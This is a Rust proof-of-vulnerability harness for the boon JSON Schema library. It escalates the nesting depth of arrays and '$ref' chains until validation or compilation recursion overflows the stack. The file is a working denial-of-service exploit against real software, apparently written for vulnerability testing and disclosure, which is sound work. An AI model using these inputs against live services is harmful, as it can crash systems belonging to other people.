// PoV: boon / instance — deep instance `[[[ … ]]]` (built in code) against `{"items":{"$ref":"#"}}` — unbounded validation recursion
// Amplifier: deep instance `[[[ … ]]]` (built in code) against `{"items":{"$ref":"#"}}` — unbounded validation recursion
// Expected terminal signal: stack overflow (StackOverflow analog).
//
//   cargo run --release --bin pov-02-instance        # escalate

fn generate(n: u64) -> Vec<u8> {
    vec![b'i'; n as usize]
}

fn consume(data: &[u8]) -> Result<(), String> {
    let n = data.len().max(1);
    match data.first().copied().unwrap_or(b'd') {
        b'r' => {
            let mut ptr = String::with_capacity(1 + 4 * n);
            ptr.push('#');
            for _ in 0..n { ptr.push_str("/not"); }
            let schema = serde_json::json!({ "$ref": ptr });
            let mut schemas = boon::Schemas::new();
            let mut compiler = boon::Compiler::new();
            compiler.add_resource("http://x/schema.json", schema).map_err(|e| e.to_string())?;
            compiler.compile("http://x/schema.json", &mut schemas).map_err(|e| e.to_string())?;
            Ok(())
        }
        b'i' => {
            let schema = serde_json::json!({ "items": { "$ref": "#" } });
            let mut schemas = boon::Schemas::new();
            let mut compiler = boon::Compiler::new();
            compiler.add_resource("http://x/schema.json", schema).map_err(|e| e.to_string())?;
            let idx = compiler.compile("http://x/schema.json", &mut schemas).map_err(|e| e.to_string())?;
            let mut instance = serde_json::Value::Array(Vec::new());
            for _ in 0..n { instance = serde_json::Value::Array(vec![instance]); }
            let _ = schemas.validate(&instance, idx);
            Ok(())
        }
        _ => {
            let mut defs = serde_json::Map::new();
            for i in 0..n {
                let body = if i + 1 < n {
                    serde_json::json!({ "$ref": format!("#/$defs/d{}", i + 1) })
                } else {
                    serde_json::json!({})
                };
                defs.insert(format!("d{i}"), body);
            }
            let mut root = serde_json::Map::new();
            root.insert("$ref".into(), serde_json::json!("#/$defs/d0"));
            root.insert("$defs".into(), serde_json::Value::Object(defs));
            let schema = serde_json::Value::Object(root);
            let mut schemas = boon::Schemas::new();
            let mut compiler = boon::Compiler::new();
            compiler.add_resource("http://x/schema.json", schema).map_err(|e| e.to_string())?;
            let idx = compiler.compile("http://x/schema.json", &mut schemas).map_err(|e| e.to_string())?;
            let _ = schemas.validate(&serde_json::json!(1), idx);
            Ok(())
        }
    }
}

// --- self-contained escalation runtime (matches the ttt2.0 PoV output protocol) ---
use std::io::Write;
use std::time::Instant;

fn bounded(msg: &str) -> String {
    let lines: Vec<&str> = msg.lines().take(40).collect();
    lines.join("\n")
}

fn escalate<G, C>(generate: G, consume: C)
where
    G: Fn(u64) -> Vec<u8>,
    C: Fn(&[u8]) -> Result<(), String>,
{
    // 60s watchdog: a background thread prints the terminal lines and exits.
    std::thread::spawn(|| {
        std::thread::sleep(std::time::Duration::from_secs(60));
        println!("timeout reached");
        let _ = std::io::stdout().flush();
        std::process::exit(3);
    });
    let mut level: u64 = 1;
    loop {
        println!("input at level {} started", level);
        let _ = std::io::stdout().flush();
        let t0 = Instant::now();
        let data = generate(level);
        let gen_us = t0.elapsed().as_micros();
        let t1 = Instant::now();
        // A recoverable Err is a benign per-level domain error (a guard): report and continue.
        // A stack overflow / allocation failure aborts the process uncaught (the real finding).
        match consume(&data) {
            Ok(()) => {
                let load_us = t1.elapsed().as_micros();
                println!(
                    "input at level {} is {} bytes, generated in {}ms and consumed in {}ms",
                    level, data.len(), gen_us, load_us
                );
            }
            Err(e) => {
                println!("--- other exception stacktrace started here --- ");
                println!("at input level {} (consumption)", level);
                println!("{}", bounded(&e));
                println!("--- other exception stacktrace ends here --- ");
            }
        }
        let _ = std::io::stdout().flush();
        level = level.saturating_mul(2);
    }
}

fn main() {
    escalate(generate, consume);
}
